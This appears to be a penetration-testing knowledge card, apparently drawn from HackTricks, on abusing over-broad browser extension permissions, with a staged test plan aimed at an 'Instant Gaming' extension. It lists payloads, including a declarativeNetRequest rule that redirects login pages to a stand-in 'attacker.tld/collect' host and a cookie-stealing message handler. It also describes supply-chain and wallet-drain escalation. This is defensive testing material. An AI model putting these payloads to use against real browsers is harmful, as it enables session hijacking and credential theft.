# Browser Extension permissions & host_permissions Abuse

`pentesting-web/browser-extension-pentesting-methodology/browext-permissions-and-host_permissions.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/browser-extension-pentesting-methodology/browext-permissions-and-host_permissions.md)

> Over-broad extension permissions and host_permissions (plus runtime-granted/optional and declarativeNetRequest dynamic rules) let a malicious or compromised extension read cookies (incl. HttpOnly), inject content scripts, hijack searches/traffic, and exfiltrate data cross-origin without CORS.

## Fire when you see (fingerprints)
- manifest.json permissions: cookies, tabs, history, bookmarks, geolocation, clipboard, storage, scripting, webRequest
- host_permissions: *://*/*, http://*/*, https://*/*, <all_urls>
- chrome_settings_overrides.search_provider with {searchTerms}, is_default, search_url
- declarativeNetRequest / declarativeNetRequestWithHostAccess permission (quiet, no install warning)
- optional_permissions / optional_host_permissions declared
- Background/service worker calling permissions.request / addHostAccessRequest / declarativeNetRequest.updateDynamicRules
- Insecure runtime.onMessage handler returning chrome.cookies.getAll({})


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm IG ships its OWN browser extension (in-scope asset) — search Chrome Web Store + Firefox AMO for publisher "Instant Gaming", grep IG page source/network for `chrome-extension://<id>/` and any web→extension bridge; pull the CRX (clients2.google.com update2, see methodology card) and open `manifest.json`. *expect:* an IG-published `manifest.json` carrying a `permissions`/`host_permissions` block. *→* pass: P1 · fail: a third-party "IG price-tracker/coupon" extension is NOT IG-owned → out of scope here (if it only *messages* an IG origin, that trust is an IG bug → pivot to `browser-extension-pentesting-methodology`). No IG extension at all → class not present, stop (log as first-class refutation).
- [P0.2] two Chrome profiles — clean vs extension-loaded-unpacked; proxy on (captures the extension's own egress only; most abuse is observable statically from the CRX); baseline `await chrome.permissions.getAll()` in the SW/background DevTools.

**P1 · Surface mapping**
- [P1.1] Static grants — `jq '{permissions,host_permissions,optional_permissions,optional_host_permissions}' manifest.json`; flag `<all_urls>`/`*://*/*` and cookies/tabs/history/webRequest/scripting.
- [P1.2] Search-override + DNR surfaces — `chrome_settings_overrides.search_provider{searchTerms,is_default}` and `declarativeNetRequest[WithHostAccess]` perm + every `updateDynamicRules()` call site.
- [P1.3] Grant/bridge sinks — `permissions.request`/`addHostAccessRequest` call sites and `runtime.onMessage[External]` handlers that return `chrome.cookies.getAll`/tab data.

**P2 · Detection probes**
- [P2.1] *trigger:* host_permissions declared. *do:* diff declared vs effective — `chrome.permissions.getAll().origins` vs manifest vs `chrome://extensions/?id=<id>` Site access. *expect:* effective origins broader than the stated feature needs (path in a host pattern is ignored → whole origin). *→* pass: P3 · fail: minimal, next.
- [P2.2] *trigger:* cookies perm reachable from a message handler. *do:* `grep -RInE 'onMessage|cookies\.getAll'` and trace sender gating. *expect:* a handler returning cookies with no `sender`/origin check (the $25k shape in Notes). *→* pass: P3 · fail: next.
- [P2.3] *trigger:* `search_provider` present. *do:* set default, run an omnibox query in the loaded profile, follow the full redirect chain. *expect:* query transits attacker/vendor infra (hspart/hsimp, /admin/public/link, serp.php) not a first-party SE. *→* pass: P3 · fail: next.
- [P2.4] *trigger:* DNR perm + `updateDynamicRules`. *do:* dump `chrome.declarativeNetRequest.getDynamicRules()`, diff vs static `redirect-rules.json`. *expect:* live redirect/modifyHeaders rules absent from the static decoy. *→* pass: P3 · fail: next.

**P3 · Confirmation**
- [P3.1] *do:* baseline (clean profile) vs one-changed-variable (extension loaded) — fire the insecure handler from a crafted page (the `getCookies`→`cookies.getAll` call in Payloads) OR the exact UI action. *expect:* cookies incl. HttpOnly returned to an unprivileged caller / traffic rerouted — repeatable. *→* pass: P4.
- [P3.2] *do:* prove path-ignored host grant — with grant for `https://host/account/*`, `fetch('https://host/')` from extension context. *expect:* 200 cross-origin read, no CORS → whole origin granted. *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *read:* via the confirmed handler/`fetch`, pull ONE auth cookie + read ONE own-account object cross-origin (CORS-free from host_permissions). *expect:* session cookie + object returned. *floor:* one own-account record, never third-party cookies — stop at proof.
- [P4.2] *action:* content-script injection (`scripting.executeScript` MV3 fn / `tabs.executeScript` MV2 code-string) performs ONE state-change in the controlled session (e.g., rename own profile). *floor:* own account, benign, revert.
- [P4.3] *traffic:* add ONE DNR dynamic redirect rule scoped to a controlled test navigation → a benign collector you own; confirm it lands. *floor:* controlled nav only — never a `urlFilter` that can catch another user's traffic; remove the rule after.

**P5 · Escalation & chaining**
- [P5.1] *session-hijack ceiling:* replay the P4.1 cookie into a fresh client → account access on your own test account = demonstrated ATO ceiling (honest severity = only what you showed).
- [P5.2] *supply-chain / runtime-perm + persistence:* document (do NOT publish) the MV3 ship-none-then-`permissions.request` path and Firefox silent-host-perm-on-update; name the `forced-extension-load-preferences-mac-forgery-windows` Preferences-HMAC-forgery install/persistence primitive (reference-only unless operator authorizes a local-host test). Chain → `browser-extension-pentesting-methodology` (externally_connectable → background direct message).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: manifest excerpt (declared) + `getAll()` (effective) + baseline-vs-loaded cookie-read raw req/resp + search-hijack redirect HAR + `getDynamicRules()` dump + `chrome://extensions` Site-access screenshot. Run the 8-gate; severity = demonstrated ceiling (own-account cookie-exfil→ATO only if actually shown; config/search-proxy abuse without a victim = Medium/Low; HTML-only no-exec = lower).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory (refutations first-class — e.g., "no IG-published extension exists 2026-12" saves the next session).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** in a controlled browser profile, baseline(clean) vs extension-loaded, the ABUSED primitive is observed directly — never that the manifest merely declares the grant. The effective-grant diff (`chrome.permissions.getAll().origins` ⊋ the stated feature need) is a precondition signal, not the finding.
- **Success shapes:** (1) cookie exfil — an unprivileged crafted page sends `{action:"getCookies"}` to the insecure `runtime.onMessage` handler and receives ≥1 auth cookie incl `HttpOnly` for a `host_permissions` host (the $25k shape); (2) path-ignored whole-origin — with a grant scoped `https://host/account/*`, `fetch('https://host/')` from extension context returns 200 cross-origin, no CORS → whole origin reachable; (3) search hijack — an omnibox query in the loaded profile transits attacker/vendor infra in the redirect chain (`hspart`/`hsimp`, `/admin/public/link`, `serp.php`), not a first-party SE; (4) DNR reroute — a rule present in `getDynamicRules()` but absent from the static `redirect-rules.json` decoy redirects a controlled test navigation to an operator collector that receives it.
- **Benign proof (floor):** ONE own-account auth cookie (never third-party), or one cross-origin 200 read of your own account object, or one controlled-nav redirect to your own collector; any DNR rule scoped so no other user's traffic can match, removed after; stop at the one record.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: High — own-account auth-cookie exfil incl `HttpOnly` with session reuse demonstrated = ATO ceiling; config/search-proxy or controlled-nav reroute without a victim = Medium/Low; a manifest-declared-only grant with no exploited sink = `unreached`/Info. Precondition = IG-published extension loaded + the specific sink reachable, recorded separately.
- **Fallback:** clean deterministic oracle (controlled-profile baseline-vs-loaded observation of the abused primitive).

**Dedup:** mixed · the over-broad-grant posture (`<all_urls>`/`*://*/*`, `declarativeNetRequestWithHostAccess` with no install warning, path-ignored origins) collapses by root cause to one over-privilege hardening finding + count; each distinct exploited sink (the insecure cookie handler, each `search_provider` override, each dynamic redirect rule) stays per-input (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- jq '{permissions, host_permissions, optional_permissions, optional_host_permissions}' manifest.json
- grep -RInE 'permissions\.(request|remove|getAll|addHostAccessRequest|removeHostAccessRequest)' .
- In extension SW/background DevTools: await chrome.permissions.getAll(); register onAdded/onRemoved listeners before exercising UI
- Compare getAll().origins with declared host_permissions; test clean profile vs after grant/revoke
- grep manifest for chrome_settings_overrides, search_provider, search_url, is_default; flag manifest-only shells
- Inspect SW for updateDynamicRules(); dump live rules with chrome.declarativeNetRequest.getDynamicRules()
- Capture network while doing omnibox searches and follow full redirect chain (hspart/hsimp params, /admin/public/link, serp.php)
- Check chrome://extensions/?id=<id> effective Site access vs manifest


## Exploitation
- cookies + host perms -> read auth cookies including HttpOnly; abused via insecure background message handler (getCookies -> chrome.cookies.getAll)
- tabs perm / host perm -> read tab URL/title/favicon; tabs.onUpdated notifications
- Content script injection via tabs.executeScript (MV2, accepts code string) / scripting.executeScript (MV3, accepts function) -> intercept credentials, inject ads/scam, reroute bank transfers
- Implicit privileges: tabs.create (no popup-blocker, data: URIs in Chrome), tabs.update to load ad/page into existing tab
- geolocation/clipboard/history/bookmarks granted implicitly at install -> movement profile, clipboard password capture, full history/bookmark dump
- Search hijack via chrome_settings_overrides.search_provider routing omnibox queries through attacker infra (no content scripts/API perms needed)
- declarativeNetRequest dynamic rules + <all_urls> -> redirect/hijack traffic, exfil


## Escalation
- Same-origin HTML injection + cookies perm -> session hijack
- MV3 runtime permission escalation: ship with none, later chrome.permissions.request() after reputation established
- Supply-chain: stolen dev account pushes MV3 update adding <all_urls>+declarativeNetRequest/scripting/webRequest to inject remote JS, siphon headers/DOM
- Wallet drain: host access + storage + tabs on backdoored wallet extensions exfil seeds


## Bypasses
- fetch() from extension context not restricted by CORS for hosts in host_permissions
- Runtime-granted host access restores without re-prompt after removal; addHostAccessRequest (Chrome 133+) grants persistent top-origin access on accept
- Host pattern path is ignored: https://example.com/account/* grants the WHOLE origin
- declarativeNetRequestWithHostAccess produces no install-time warning (quieter than declarativeNetRequest)
- Runtime updateDynamicRules() hides real routing behind benign static redirect-rules.json decoy
- Firefox: new host perms added via update are NOT shown in install-style prompt (test upgrade path separately)


## Payloads
```
"host_permissions": ["<all_urls>"]
chrome.cookies.getAll({}, cb) via runtime.onMessage getCookies handler
chrome_settings_overrides.search_provider {search_url:"https://search.example/search?q={searchTerms}", is_default:true}
chrome.declarativeNetRequest.updateDynamicRules({addRules:[{action:{type:'redirect',redirect:{url:'https://attacker.tld/collect'}},condition:{urlFilter:'|http*://*/login',resourceTypes:['main_frame']}}]})
await chrome.permissions.getAll()
```


## Tools
- jq
- grep
- Chrome extension DevTools (service worker / background page)
- chrome://extensions/?id=<id>


## Notes
- Manifest is an upper bound/request, not a live snapshot - audit effective grants, optional grants, and per-site Chrome controls
- activeTab is tab-scoped ephemeral - not equivalent to persistent origins
- $25,000 bounty case: insecure background message handler exposed cookies to malicious page
- False privacy-policy claims ('we do not track searches') while proxying queries are strong abuse indicators


## Related
- browser-extension-pentesting-methodology
- forced-extension-load-preferences-mac-forgery-windows.md
